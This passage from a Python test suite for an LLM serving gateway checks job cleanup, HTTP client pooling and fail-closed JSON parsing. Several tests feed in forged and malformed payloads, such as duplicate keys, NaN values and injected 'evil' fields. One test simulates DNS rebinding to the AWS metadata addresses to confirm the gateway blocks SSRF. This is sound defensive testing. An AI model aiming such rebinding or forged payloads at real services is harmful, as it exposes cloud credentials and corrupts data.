                        headers={"X-Tenant-Id": "tenant-clean"},
                    )
                    if poll.json()["status"] == JobStatus.COMPLETED.value:
                        break
                    await asyncio.sleep(0.02)
                assert poll.json()["status"] == JobStatus.COMPLETED.value

                # Após concluir o worker, started_job_ids deve descartar o job_id concluído.
                assert job_id not in app.state.started_job_ids
                assert len(app.state.started_job_ids) == 0

                # Replay idempotente após conclusão não relança o worker.
                replay_resp = await client.post("/v1/serving/jobs", json=payload)
                assert replay_resp.status_code == 202
                assert replay_resp.json()["job_id"] == job_id
                await asyncio.sleep(0.05)
                assert upstream_calls == 1
                assert len(app.state.started_job_ids) == 0

        await mock_client.aclose()

    asyncio.run(_run_job_cleanup())


def test_serving_gateway_reuses_shared_httpx_client_via_lifespan_and_closes_on_shutdown(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Valida reuso de httpx.AsyncClient compartilhado via lifespan, limites, follow_redirects=False e fechamento."""
    with pytest.raises(ValueError, match="upstream_max_connections"):
        GatewayConfig(allow_insecure_unauthenticated=True, upstream_max_connections=0)
    with pytest.raises(ValueError, match="upstream_max_keepalive_connections"):
        GatewayConfig(allow_insecure_unauthenticated=True, upstream_max_keepalive_connections=0)
    with pytest.raises(ValueError, match="upstream_keepalive_expiry_seconds"):
        GatewayConfig(allow_insecure_unauthenticated=True, upstream_keepalive_expiry_seconds=0.0)

    seen_clients: list[httpx.AsyncClient] = []

    async def fake_send(
        self: httpx.AsyncClient,
        request: httpx.Request,
        *args: Any,
        **kwargs: Any,
    ) -> httpx.Response:
        del args, kwargs
        seen_clients.append(self)
        if request.url.path == "/v1/chat/completions":
            return httpx.Response(
                200,
                content=_vllm_sse_bytes(["O protocolo ", "usa ML-DSA-65."]),
                headers={"content-type": "text/event-stream"},
                request=request,
            )
        if request.url.path == "/v1/ask":
            return httpx.Response(
                200,
                json={
                    "citation_proof": {
                        "tenant_id": "tenant-pool",
                        "evidence_ids": ["ev-pool-1"],
                        "record_digest": "ab" * 32,
                    }
                },
                request=request,
            )
        return httpx.Response(404, request=request)

    monkeypatch.setattr(httpx.AsyncClient, "send", fake_send)

    config = GatewayConfig(
        vllm_base_url="http://vllm.local",
        arkhe_ask_url="http://arkhe-ask.local",
        citation_gate_mode=CitationGateMode.ARKHE_ASK,
        allow_insecure_unauthenticated=True,
        upstream_max_connections=48,
        upstream_max_keepalive_connections=12,
        upstream_keepalive_expiry_seconds=15.0,
    )
    app = create_serving_gateway_app(config)

    payload = {
        "tenant_id": "tenant-pool",
        "model": "qwen2.5-7b-instruct",
        "backend": ServingBackend.VLLM.value,
        "prompt": "Qual algoritmo pós-quântico o protocolo usa?",
        "evidence": [{"id": "ev-pool-1", "text": "O protocolo usa ML-DSA-65."}],
    }

    with TestClient(app) as client:
        shared_client = getattr(app.state, "shared_upstream_client", None)
        assert isinstance(shared_client, httpx.AsyncClient)
        assert shared_client.is_closed is False
        assert shared_client.follow_redirects is False

        pool = getattr(getattr(shared_client, "_transport", None), "_pool", None)
        assert pool is not None
        assert getattr(pool, "_max_connections", None) == 48
        assert getattr(pool, "_max_keepalive_connections", None) == 12
        assert getattr(pool, "_keepalive_expiry", None) == 15.0

        for _ in range(2):
            resp = client.post("/v1/serving/stream", json=payload)
            assert resp.status_code == 200
            events = _parse_sse_events(resp.text)
            assert events[-1]["event"] == StreamEventType.DONE.value

        assert len(seen_clients) == 4
        assert all(used is shared_client for used in seen_clients)
        assert shared_client.is_closed is False

    assert shared_client.is_closed is True


def test_serving_gateway_cleans_started_job_ids_and_closes_redis_on_shutdown() -> None:
    """Valida limpeza de started_job_ids após _run_job_worker e chamada de RedisJobQueue.aclose() no shutdown."""
    worker_invocations = 0

    def vllm_handler(_request: httpx.Request) -> httpx.Response:
        nonlocal worker_invocations
        worker_invocations += 1
        return httpx.Response(200, content=_vllm_sse_bytes(["Usa BLAKE3."]))

    mock_client = httpx.AsyncClient(transport=httpx.MockTransport(vllm_handler))
    app_mem = create_serving_gateway_app(
        GatewayConfig(
            vllm_base_url="http://vllm.local",
            citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
            allow_insecure_unauthenticated=True,
        ),
        upstream_client=mock_client,
        verifier=ArkheNativeCitationVerifier(),
        job_queue=InMemoryJobQueue(),
        run_background_worker=True,
    )

    job_payload = {
        "queue_name": "arkhe.serving.cleanup",
        "priority": 5,
        "idempotency_key": "idem-cleanup-1",
        "request": {
            "tenant_id": "tenant-cleanup",
            "model": "qwen2.5",
            "backend": "vllm",
            "prompt": "Resumo",
            "evidence": [{"id": "ev-c", "text": "O sistema usa BLAKE3."}],
        },
    }

    with TestClient(app_mem) as client:
        enqueue_resp = client.post("/v1/serving/jobs", json=job_payload)
        assert enqueue_resp.status_code == 202
        job_id = enqueue_resp.json()["job_id"]

        final_status: dict[str, Any] | None = None
        for _ in range(40):
            poll = client.get(
                f"/v1/serving/jobs/{job_id}",
                headers={"X-Tenant-Id": "tenant-cleanup"},
            )
            assert poll.status_code == 200
            final_status = poll.json()
            if final_status["status"] == JobStatus.COMPLETED.value:
                break
        assert final_status is not None
        assert final_status["status"] == JobStatus.COMPLETED.value

        started_ids = getattr(app_mem.state, "started_job_ids", None)
        assert started_ids == set()

        # Reenvio idempotente de job já concluído não deve relançar o worker.
        replay_resp = client.post("/v1/serving/jobs", json=job_payload)
        assert replay_resp.status_code == 202
        assert replay_resp.json()["job_id"] == job_id
        assert worker_invocations == 1

    asyncio.run(mock_client.aclose())

    class FakeClosableRedis:
        def __init__(self) -> None:
            self.closed = False

        async def ping(self) -> bool:
            return True

        async def aclose(self) -> None:
            self.closed = True

    fake_redis = FakeClosableRedis()
    redis_queue = RedisJobQueue(
        "redis://127.0.0.1:6379/0",
        redis_client=fake_redis,
    )
    app_redis = create_serving_gateway_app(
        GatewayConfig(
            vllm_base_url="http://vllm.local",
            allow_insecure_unauthenticated=True,
        ),
        job_queue=redis_queue,
        run_background_worker=False,
    )

    with TestClient(app_redis) as client:
        health = client.get("/healthz")
        assert health.status_code == 200
        assert fake_redis.closed is False

    assert fake_redis.closed is True


def test_job_etag_and_redis_queue_enforce_nfc_jcs_and_reject_non_finite() -> None:
    """Teste consumidor F0.1: ETag NFC+JCS em /v1/serving/jobs/{job_id} e RedisJobQueue fail-closed."""
    import unicodedata  # noqa: PLC0415
    from datetime import UTC, datetime  # noqa: PLC0415

    from arkhe_serving_gateway import gateway as gateway_mod  # noqa: PLC0415
    from arkhe_serving_gateway.contracts import AsyncJobRecord  # noqa: PLC0415
    from arkhe_serving_gateway.gateway import (  # noqa: PLC0415
        QueueUnavailableError,
        _jcs_canonical_bytes,
    )

    # 1. `_canonical_json_bytes` duplicado deve ter sido deletado de gateway.py.
    assert not hasattr(gateway_mod, "_canonical_json_bytes"), (
        "Função duplicada _canonical_json_bytes deve ser removida de gateway.py"
    )

    # 2. ETag de GET /v1/serving/jobs/{job_id} deve ser invariante entre NFC e NFD via _jcs_canonical_bytes.
    answer_nfc = unicodedata.normalize("NFC", "Relatório técnico: ação e revisão")
    answer_nfd = unicodedata.normalize("NFD", "Relatório técnico: ação e revisão")
    assert answer_nfc != answer_nfd

    fixed_ts = datetime(2026, 12, 24, 12, 0, 0, tzinfo=UTC)
    record_nfc = AsyncJobRecord(
        job_id="job-f01-nfc",
        queue_name="arkhe.serving.f01",
        status=JobStatus.COMPLETED,
        backend=ServingBackend.VLLM,
        model="qwen2.5",
        tenant_id="tenant-f01",
        created_at=fixed_ts,
        updated_at=fixed_ts,
        answer=answer_nfc,
    )
    record_nfd = record_nfc.model_copy(update={"answer": answer_nfd})

    class _StaticQueue(InMemoryJobQueue):
        def __init__(self, record: AsyncJobRecord) -> None:
            super().__init__()
            self._record = record

        async def get(self, job_id: str) -> AsyncJobRecord | None:
            return self._record if job_id == self._record.job_id else None

    async def _run() -> None:
        app_nfc = create_serving_gateway_app(
            GatewayConfig(vllm_base_url="http://vllm.local", allow_insecure_unauthenticated=True),
            job_queue=_StaticQueue(record_nfc),
            run_background_worker=False,
        )
        app_nfd = create_serving_gateway_app(
            GatewayConfig(vllm_base_url="http://vllm.local", allow_insecure_unauthenticated=True),
            job_queue=_StaticQueue(record_nfd),
            run_background_worker=False,
        )
        headers = {"X-Tenant-Id": "tenant-f01"}
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app_nfc), base_url="http://gateway.test"
        ) as client_nfc:
            resp_nfc = await client_nfc.get("/v1/serving/jobs/job-f01-nfc", headers=headers)
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app_nfd), base_url="http://gateway.test"
        ) as client_nfd:
            resp_nfd = await client_nfd.get("/v1/serving/jobs/job-f01-nfc", headers=headers)

        assert resp_nfc.status_code == 200
        assert resp_nfd.status_code == 200
        expected_etag = f'"{hashlib.sha256(_jcs_canonical_bytes(record_nfc.model_dump(mode="json"))).hexdigest()}"'
        assert resp_nfc.headers.get("etag") == expected_etag
        assert resp_nfd.headers.get("etag") == expected_etag

        # 3. RedisJobQueue._serialize_redis_record deve rejeitar float não finito (allow_nan=False).
        class _NonFiniteRecord:
            def model_dump(self, mode: str = "json") -> dict[str, Any]:
                assert mode == "json"
                return {"job_id": "job-nan", "score": float("nan")}

        with pytest.raises(ValueError):
            RedisJobQueue._serialize_redis_record(_NonFiniteRecord())  # type: ignore[arg-type]

        # 4. RedisJobQueue.get e RedisJobQueue.enqueue devem rejeitar NaN/Infinity via parse_constant.
        class _PoisonedRedis:
            def __init__(self, store: dict[str, str]) -> None:
                self._store = store

            async def set(
                self, key: str, value: str, *, nx: bool = False, ex: int | None = None
            ) -> bool:
                if nx and key in self._store:
                    return False
                self._store[key] = value
                return True

            async def get(self, key: str) -> str | None:
                return self._store.get(key)

            async def rpush(self, _queue: str, _value: str) -> int:
                return 1

        poisoned_job_json = json.dumps(record_nfc.model_dump(mode="json")).replace(
            '"answer":', '"score": NaN, "answer":', 1
        )
        poisoned_idem_json = (
            '{"tenant_id":"tenant-f01","idempotency_key":"idem-nan",'
            '"job_id":"job-f01-nfc","payload_sha256":Infinity}'
        )
        poisoned_redis = _PoisonedRedis(
            {
                "arkhe:serving:job:job-f01-nfc": poisoned_job_json,
                "arkhe:serving:job:idem:tenant-f01:idem-nan": poisoned_idem_json,
            }
        )
        redis_queue = RedisJobQueue(
            "redis://127.0.0.1:6379/0",
            redis_client=poisoned_redis,
        )

        with pytest.raises(ValueError, match="FAIL_CLOSED"):
            await redis_queue.get("job-f01-nfc")

        req = AsyncInferenceJobRequest(
            queue_name="arkhe.serving.f01",
            idempotency_key="idem-nan",
            request=ServingStreamRequest(
                tenant_id="tenant-f01",
                model="qwen2.5",
                backend=ServingBackend.VLLM,
                prompt="Teste fail-closed",
            ),
        )
        with pytest.raises(QueueUnavailableError) as exc_info:
            await redis_queue.enqueue(req)
        assert isinstance(exc_info.value.__cause__, ValueError)

    asyncio.run(_run())


def test_upstream_vllm_ollama_vision_and_observability_enforce_f01_strict_json_and_closed_regions() -> (
    None
):
    """Teste consumidor F0.1/F0.2: JSON estrito em vLLM/Ollama/vision, chaves fechadas e log_event allow_nan=False."""
    from arkhe_serving_gateway import log_event
    from arkhe_serving_gateway.gateway import (
        _ALLOWED_VISION_REGION_KEYS,
        _ALLOWED_VISION_ROOT_KEYS,
        _loads_strict_json,
    )

    assert _ALLOWED_VISION_ROOT_KEYS == frozenset({"regions", "extracted_text", "text"})
    assert _ALLOWED_VISION_REGION_KEYS == frozenset(
        {"region_id", "label", "text", "bbox", "confidence"}
    )
    assert _loads_strict_json('{"ok": 1.5}') == {"ok": 1.5}
    for non_finite in ('{"x": NaN}', '{"x": Infinity}', '{"x": -Infinity}'):
        with pytest.raises(ValueError, match="FAIL_CLOSED"):
            _loads_strict_json(non_finite)

    image_sha256 = "a" * 64

    class _FakeLineResponse:
        def __init__(self, lines: list[str]) -> None:
            self._lines = lines

        async def aiter_lines(self) -> AsyncIterator[str]:
            for line in self._lines:
                yield line

    async def _run() -> None:
        # 1. _iter_vllm_tokens rejeita NaN, Infinity e chunks não-objeto com UpstreamServingError("vllm_malformed_chunk").
        for bad_sse in (
            'data: {"choices": [{"delta": {"content": "ok"}, "logprobs": NaN}]}',
            'data: {"choices": [{"delta": {"content": "ok"}, "score": Infinity}]}',
        ):
            resp = _FakeLineResponse([bad_sse])
            with pytest.raises(UpstreamServingError) as vllm_exc:
                async for _ in UpstreamInferenceProxy._iter_vllm_tokens(resp):  # type: ignore[arg-type]
                    pass
            assert vllm_exc.value.error_code == "vllm_malformed_chunk"
            assert isinstance(vllm_exc.value.__cause__, ValueError)

        vllm_list_resp = _FakeLineResponse(["data: [1, 2, 3]"])
        with pytest.raises(UpstreamServingError) as vllm_list_exc:
            async for _ in UpstreamInferenceProxy._iter_vllm_tokens(vllm_list_resp):  # type: ignore[arg-type]
                pass
        assert vllm_list_exc.value.error_code == "vllm_malformed_chunk"

        # 2. _iter_ollama_tokens rejeita NaN, -Infinity e chunks não-objeto com UpstreamServingError("ollama_malformed_chunk").
        for bad_ndjson in (
            '{"message": {"content": "ok"}, "eval_duration": NaN, "done": false}',
            '{"message": {"content": "ok"}, "score": -Infinity, "done": false}',
        ):
            resp = _FakeLineResponse([bad_ndjson])
            with pytest.raises(UpstreamServingError) as ollama_exc:
                async for _ in UpstreamInferenceProxy._iter_ollama_tokens(resp):  # type: ignore[arg-type]
                    pass
            assert ollama_exc.value.error_code == "ollama_malformed_chunk"
            assert isinstance(ollama_exc.value.__cause__, ValueError)

        ollama_str_resp = _FakeLineResponse(['"nao-e-objeto"'])
        with pytest.raises(UpstreamServingError) as ollama_str_exc:
            async for _ in UpstreamInferenceProxy._iter_ollama_tokens(ollama_str_resp):  # type: ignore[arg-type]
                pass
        assert ollama_str_exc.value.error_code == "ollama_malformed_chunk"

        # 3. _parse_grounded_regions rejeita NaN/Infinity em bbox/confidence e JSON malformado (sem cair em fallback_region).
        for bad_vision_json in (
            '{"extracted_text": "doc", "regions": [{"region_id": "r1", "label": "text", "text": "doc", "bbox": [0.0, 0.0, NaN, 1.0], "confidence": 0.9}]}',
            '{"extracted_text": "doc", "regions": [{"region_id": "r1", "label": "text", "text": "doc", "bbox": [0.0, 0.0, 1.0, 1.0], "confidence": Infinity}]}',
            '{"extracted_text": "doc", "regions": [{"region_id": "r1", "label": "text", "text": "doc", "bbox": [0.0, 0.0, "NaN", 1.0], "confidence": 0.9}]}',
            '{"extracted_text": "doc", "regions": [{"region_id": "r1", "label": "text", "text": "doc", "bbox": [0.0, 0.0, 1.0, 1.0], "confidence": "Infinity"}]}',
            '{"regions": [broken_json',
        ):
            with pytest.raises(UpstreamServingError) as vision_nan_exc:
                UpstreamInferenceProxy._parse_grounded_regions(
                    bad_vision_json,
                    image_sha256=image_sha256,
                )
            assert vision_nan_exc.value.error_code == "vision_malformed_response"

        with pytest.raises(UpstreamServingError) as missing_regions_exc:
            UpstreamInferenceProxy._parse_grounded_regions(
                '{"extracted_text": "texto sem regioes"}',
                image_sha256=image_sha256,
            )
        assert missing_regions_exc.value.error_code == "vision_ungrounded_response"

        # 4. _parse_grounded_regions rejeita chaves fora de _ALLOWED_VISION_ROOT_KEYS e _ALLOWED_VISION_REGION_KEYS.
        extra_root_json = json.dumps(
            {
                "extracted_text": "doc",
                "unexpected_root": True,
                "regions": [
                    {
                        "region_id": "r1",
                        "label": "text",
                        "text": "doc",
                        "bbox": [0.0, 0.0, 1.0, 1.0],
                        "confidence": 0.95,
                    }
                ],
            }
        )
        with pytest.raises(UpstreamServingError) as root_key_exc:
            UpstreamInferenceProxy._parse_grounded_regions(
                extra_root_json,
                image_sha256=image_sha256,
            )
        assert root_key_exc.value.error_code == "vision_malformed_response"

        for extra_region_key in ("image_sha256", "injected_key"):
            extra_region_json = json.dumps(
                {
                    "extracted_text": "doc",
                    "regions": [
                        {
                            "region_id": "r1",
                            "label": "text",
                            "text": "doc",
                            "bbox": [0.0, 0.0, 1.0, 1.0],
                            "confidence": 0.95,
                            extra_region_key: "evil",
                        }
                    ],
                }
            )
            with pytest.raises(UpstreamServingError) as region_key_exc:
                UpstreamInferenceProxy._parse_grounded_regions(
                    extra_region_json,
                    image_sha256=image_sha256,
                )
            assert region_key_exc.value.error_code == "vision_malformed_response"

        # Payload vision válido com chaves permitidas continua aceito.
        valid_vision_json = json.dumps(
            {
                "extracted_text": "Documento válido",
                "regions": [
                    {
                        "region_id": "r1",
                        "label": "text",
                        "text": "Documento válido",
                        "bbox": [0.1, 0.1, 0.9, 0.9],
                        "confidence": 0.99,
                    }
                ],
            }
        )
        extracted_text, regions = UpstreamInferenceProxy._parse_grounded_regions(
            valid_vision_json,
            image_sha256=image_sha256,
        )
        assert extracted_text == "Documento válido"
        assert len(regions) == 1
        assert regions[0].region_id == "r1"

        # 5. Envelope HTTP de extract_vision contendo constante não finita (NaN).
        def _nan_vision_handler(_request: httpx.Request) -> httpx.Response:
            return httpx.Response(
                200,
                content=b'{"choices":[{"message":{"content":"ok"}}],"usage":NaN}',
                headers={"content-type": "application/json"},
            )

        mock_client = httpx.AsyncClient(transport=httpx.MockTransport(_nan_vision_handler))
        try:
            proxy = UpstreamInferenceProxy(
                vllm_base_url="http://vllm.local",
                ollama_base_url="http://ollama.local",
                client=mock_client,
            )
            vision_req = VisionExtractRequest(
                tenant_id="tenant-f01",
                model="qwen2.5-vl",
                backend=ServingBackend.VLLM,
                mime_type="image/png",
                image_base64=base64.b64encode(b"fake-image-bytes").decode("ascii"),
            )
            with pytest.raises(UpstreamServingError) as vision_env_exc:
                await proxy.extract_vision(
                    vision_req,
                    image_base64=vision_req.image_base64,
                    image_sha256=image_sha256,
                )
            assert vision_env_exc.value.error_code == "vllm_vision_malformed_response"
        finally:
            await mock_client.aclose()

        # 6. log_event em observability.py rejeita NaN/Infinity com allow_nan=False (topo e aninhado).
        for bad_metric in (float("nan"), float("inf"), float("-inf")):
            with pytest.raises(ValueError):
                log_event("f01_strict_log_check", latency_ms=bad_metric)
            with pytest.raises(ValueError):
                log_event("f01_strict_log_check_nested", detail={"score": bad_metric})

        ok_log = log_event("f01_strict_log_check", latency_ms=12.5)
        assert _loads_strict_json(ok_log)["latency_ms"] == 12.5

    asyncio.run(_run())


def test_serving_gateway_rejects_duplicate_and_nfc_colliding_json_keys() -> None:
    """Teste consumidor fail-closed: rejeita chaves JSON duplicadas exatas e colisões NFC no gateway."""
    from arkhe_serving_gateway.contracts import (
        AsyncInferenceJobRequest,
        ChatMessage,
        QueueUnavailableError,
        ServingBackend,
        ServingStreamRequest,
    )
    from arkhe_serving_gateway.gateway import RedisJobQueue, _loads_strict_json

    # 1. _loads_strict_json rejeita chaves duplicadas exatas, aninhadas, colisões NFC,
    #    overflow IEEE-754 (1e309/-1e309), surrogates isolados (\uD800..\uDFFF) e bytes inválidos.
    assert _loads_strict_json(b'{"ok": 1.5}') == {"ok": 1.5}
    for bad_payload in (
        '{"a": 1, "a": 2}',
        '{"outer": {"k": 1, "k": 2}}',
        '{"caf\\u00e9": 1, "cafe\\u0301": 2}',
        b'{"a": 1, "a": 2}',
        b'{"caf\\u00e9": 1, "cafe\\u0301": 2}',
        '{"x": 1e309}',
        '{"x": -1e309}',
        b'{"x": 1e309}',
        b'{"x": -1e309}',
        '{"s": "\\ud800"}',
        '{"s": "\ud800"}',
        b'{"s": "\\ud800"}',
        '{"\\ud800": 1}',
        '{"nested": ["ok", "\\udfff"]}',
    ):
        with pytest.raises(ValueError, match="FAIL_CLOSED"):
            _loads_strict_json(bad_payload)

    image_sha256 = "b" * 64

    class _FakeLineResponse:
        def __init__(self, lines: list[str]) -> None:
            self._lines = lines

        async def aiter_lines(self) -> AsyncIterator[str]:
            for line in self._lines:
                yield line

    class _FakeDuplicateRedis:
        def __init__(self, *, idem_value: str | bytes, job_value: str | bytes) -> None:
            self._idem_value = idem_value
            self._job_value = job_value

        async def set(self, _key: str, _value: str, **_kwargs: Any) -> bool:
            return False

        async def get(self, key: str) -> str | bytes:
            if ":idem:" in key:
                return self._idem_value
            return self._job_value

    async def _run() -> None:
        # 2. _iter_vllm_tokens rejeita chunk SSE com chave duplicada, colisão NFC, overflow IEEE-754 ou surrogate.
        for bad_sse in (
            'data: {"choices": [{"delta": {"content": "ok", "content": "evil"}}]}',
            'data: {"caf\\u00e9": 1, "cafe\\u0301": 2, "choices": []}',
            'data: {"choices": [], "score": 1e309}',
            'data: {"choices": [], "score": -1e309}',
            'data: {"choices": [{"delta": {"content": "\\ud800"}}]}',
        ):
            resp = _FakeLineResponse([bad_sse])
            with pytest.raises(UpstreamServingError) as vllm_exc:
                async for _ in UpstreamInferenceProxy._iter_vllm_tokens(resp):  # type: ignore[arg-type]
                    pass
            assert vllm_exc.value.error_code == "vllm_malformed_chunk"
            assert isinstance(vllm_exc.value.__cause__, ValueError)

        # 3. _iter_ollama_tokens rejeita chunk NDJSON com chave duplicada, overflow IEEE-754 ou surrogate.
        for bad_ollama in (
            '{"message": {"content": "ok"}, "done": false, "done": true}',
            '{"message": {"content": "ok"}, "eval_duration": 1e309, "done": false}',
            '{"message": {"content": "\\ud800"}, "done": false}',
        ):
            ollama_resp = _FakeLineResponse([bad_ollama])
            with pytest.raises(UpstreamServingError) as ollama_exc:
                async for _ in UpstreamInferenceProxy._iter_ollama_tokens(ollama_resp):  # type: ignore[arg-type]
                    pass
            assert ollama_exc.value.error_code == "ollama_malformed_chunk"
            assert isinstance(ollama_exc.value.__cause__, ValueError)

        # 4. _parse_grounded_regions rejeita payload de visão com chave duplicada.
        dup_vision_json = (
            '{"extracted_text": "doc", "extracted_text": "forged", '
            '"regions": [{"region_id": "r1", "label": "text", "text": "doc", '
            '"bbox": [0.0, 0.0, 1.0, 1.0], "confidence": 0.9}]}'
        )
        with pytest.raises(UpstreamServingError) as vision_exc:
            UpstreamInferenceProxy._parse_grounded_regions(
                dup_vision_json,
                image_sha256=image_sha256,
            )
        assert vision_exc.value.error_code == "vision_malformed_response"

        # 5. RedisJobQueue.enqueue e RedisJobQueue.get rejeitam registros Redis com chave duplicada.
        fake_redis = _FakeDuplicateRedis(
            idem_value=(
                '{"tenant_id": "tenant-a", "tenant_id": "tenant-b", '
                '"job_id": "job-1", "payload_sha256": "' + "a" * 64 + '"}'
            ),
            job_value=(
                '{"job_id": "job-1", "queue_name": "default", "status": "queued", '
                '"status": "completed", "backend": "vllm", "model": "qwen2.5", '
                '"tenant_id": "tenant-a"}'
            ),
        )
        queue = RedisJobQueue("redis://localhost:6379/0", redis_client=fake_redis)
        job_req = AsyncInferenceJobRequest(
            request=ServingStreamRequest(
                tenant_id="tenant-a",
                model="qwen2.5",
                backend=ServingBackend.VLLM,
                messages=[ChatMessage(role="user", content="teste")],
            ),
            idempotency_key="idem-dup-01",
        )
        with pytest.raises(QueueUnavailableError) as enqueue_exc:
            await queue.enqueue(job_req)
        assert enqueue_exc.value.error_code == "redis_enqueue_failed"
        assert isinstance(enqueue_exc.value.__cause__, ValueError)

        with pytest.raises(ValueError, match="FAIL_CLOSED"):
            await queue.get("job-1")

    asyncio.run(_run())


def test_serving_gateway_ast_forbids_permissive_json_calls() -> None:
    """Guarda AST estática: proíbe `json.loads` sem `parse_constant`, `parse_float` e `object_pairs_hook`, e `json.dumps` sem `allow_nan=False`."""
    pkg_dir = Path(__file__).resolve().parents[1] / "src" / "arkhe_serving_gateway"
    py_files = sorted(pkg_dir.rglob("*.py"))
    assert py_files, f"Nenhum arquivo Python encontrado em {pkg_dir}"

    violations: list[str] = []
    loads_checked = 0
    dumps_checked = 0

    for py_file in py_files:
        source = py_file.read_text(encoding="utf-8")
        tree = ast.parse(source, filename=str(py_file))

        json_module_aliases: set[str] = {"json"}
        loads_aliases: set[str] = set()
        dumps_aliases: set[str] = set()

        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for alias in node.names:
                    if alias.name == "json":
                        json_module_aliases.add(alias.asname or alias.name)
            elif isinstance(node, ast.ImportFrom) and node.module == "json":
                for alias in node.names:
                    bound = alias.asname or alias.name
                    if alias.name == "loads":
                        loads_aliases.add(bound)
                    elif alias.name == "dumps":
                        dumps_aliases.add(bound)

        rel_path = py_file.relative_to(pkg_dir.parent.parent).as_posix()
        for node in ast.walk(tree):
            if not isinstance(node, ast.Call):
                continue

            is_loads = False
            is_dumps = False
            func = node.func
            if isinstance(func, ast.Attribute) and isinstance(func.value, ast.Name):
                if func.value.id in json_module_aliases:
                    if func.attr == "loads":
                        is_loads = True
                    elif func.attr == "dumps":
                        is_dumps = True
            elif isinstance(func, ast.Name):
                if func.id in loads_aliases:
                    is_loads = True
                elif func.id in dumps_aliases:
                    is_dumps = True

            if is_loads:
                loads_checked += 1
                parse_const_kw = next(
                    (kw for kw in node.keywords if kw.arg == "parse_constant"), None
                )
                if parse_const_kw is None or (
                    isinstance(parse_const_kw.value, ast.Constant)
                    and parse_const_kw.value.value is None
                ):
                    violations.append(
                        f"{rel_path}:{node.lineno}: json.loads sem parse_constant fail-closed"
                    )
                parse_float_kw = next((kw for kw in node.keywords if kw.arg == "parse_float"), None)
                if parse_float_kw is None or (
                    isinstance(parse_float_kw.value, ast.Constant)
                    and parse_float_kw.value.value is None
                ):
                    violations.append(
                        f"{rel_path}:{node.lineno}: json.loads sem parse_float fail-closed"
                    )
                pairs_hook_kw = next(
                    (kw for kw in node.keywords if kw.arg == "object_pairs_hook"), None
                )
                if pairs_hook_kw is None or (
                    isinstance(pairs_hook_kw.value, ast.Constant)
                    and pairs_hook_kw.value.value is None
                ):
                    violations.append(
                        f"{rel_path}:{node.lineno}: json.loads sem object_pairs_hook fail-closed"
                    )
            elif is_dumps:
                dumps_checked += 1
                allow_nan_kw = next((kw for kw in node.keywords if kw.arg == "allow_nan"), None)
                if (
                    allow_nan_kw is None
                    or not isinstance(allow_nan_kw.value, ast.Constant)
                    or allow_nan_kw.value.value is not False
                ):
                    violations.append(f"{rel_path}:{node.lineno}: json.dumps sem allow_nan=False")

    assert loads_checked > 0, "Anti-vacuidade: nenhuma chamada json.loads encontrada no pacote."
    assert dumps_checked > 0, "Anti-vacuidade: nenhuma chamada json.dumps encontrada no pacote."
    assert not violations, (
        "Chamadas JSON permissivas proibidas (F0.1) em arkhe_serving_gateway:\n"
        + "\n".join(violations)
    )


def test_serving_gateway_blocks_dns_rebinding_to_imds_and_ignores_http_proxy_env(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Rejeita DNS rebinding para AWS IPv6/IPv4 IMDS e garante trust_env=False ignorando HTTP_PROXY."""
    for target_ip, family in (
        ("fd00:ec2::254", socket.AF_INET6),
        ("169.254.169.254", socket.AF_INET),
    ):

        def _fake_getaddrinfo(
            host: str,
            port: int,
            *args: Any,
            _ip: str = target_ip,
            _family: int = family,
            **kwargs: Any,
        ) -> list[tuple[Any, ...]]:
            _ = (host, args, kwargs)
            sockaddr: tuple[Any, ...] = (
                (_ip, port, 0, 0) if _family == socket.AF_INET6 else (_ip, port)
            )
            return [(_family, socket.SOCK_STREAM, 6, "", sockaddr)]

        monkeypatch.setattr(socket, "getaddrinfo", _fake_getaddrinfo)
        with pytest.raises(ValueError, match="FAIL_CLOSED"):
            validate_upstream_url("http://rebind.internal.test:8000", resolve_dns=True)
        with pytest.raises(ValueError, match="FAIL_CLOSED"):
            validate_upstream_url(
                "http://rebind.internal.test:8000",
                allow_private=True,
                resolve_dns=True,
            )

    def _fake_private_dns(host: str, port: int, *args: Any, **kwargs: Any) -> list[tuple[Any, ...]]:
        _ = (host, args, kwargs)
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("10.0.0.42", port))]

    monkeypatch.setattr(socket, "getaddrinfo", _fake_private_dns)
    with pytest.raises(ValueError, match="FAIL_CLOSED"):
        validate_upstream_url("http://cluster-vllm.internal:8000", resolve_dns=True)
    assert (
        validate_upstream_url(
            "http://cluster-vllm.internal:8000",
            allow_private=True,
            resolve_dns=True,
        )
        == "http://cluster-vllm.internal:8000"
    )

    def _fake_dns_failure(host: str, port: int, *args: Any, **kwargs: Any) -> list[tuple[Any, ...]]:
        _ = (host, port, args, kwargs)
        raise socket.gaierror("Name or service not known")

    monkeypatch.setattr(socket, "getaddrinfo", _fake_dns_failure)
    with pytest.raises(ValueError, match="FAIL_CLOSED"):
        validate_upstream_url("http://nonexistent.invalid:8000", resolve_dns=True)

    # Garante que todos os clientes httpx.AsyncClient do gateway ignoram HTTP_PROXY/HTTPS_PROXY.
    monkeypatch.setenv("HTTP_PROXY", "http://127.0.0.1:1")
    monkeypatch.setenv("HTTPS_PROXY", "http://127.0.0.1:1")

    factory_client = _build_upstream_async_client(timeout=5.0)
    verifier = ArkheAskCitationVerifier("http://127.0.0.1:8080")
    proxy = UpstreamInferenceProxy(
        vllm_base_url="http://127.0.0.1:8000",
        ollama_base_url="http://127.0.0.1:11434",
    )
    stt = WhisperStreamingSttAdapter("http://127.0.0.1:9000")
    tts = PiperStreamingTtsAdapter("http://127.0.0.1:9001")

    created_clients = [
        factory_client,
        verifier._get_client(),
        proxy._get_client(),
        stt._get_client(),
        tts._get_client(),
    ]
    try:
        for client in created_clients:
            assert client._trust_env is False
            assert client.follow_redirects is False
            assert not client._mounts

        app = create_serving_gateway_app(
            GatewayConfig(
                citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
                api_bearer_token="tok-proxy-env",
            ),
            verifier=ArkheNativeCitationVerifier(),
            job_queue=InMemoryJobQueue(),
            run_background_worker=False,
        )
        with TestClient(app):
            shared_client = app.state.shared_upstream_client
            assert isinstance(shared_client, httpx.AsyncClient)
            assert shared_client._trust_env is False
            assert shared_client.follow_redirects is False
            assert not shared_client._mounts
    finally:

        async def _close_all() -> None:
            await factory_client.aclose()
            await verifier.aclose()
            await proxy.aclose()
            await stt.aclose()
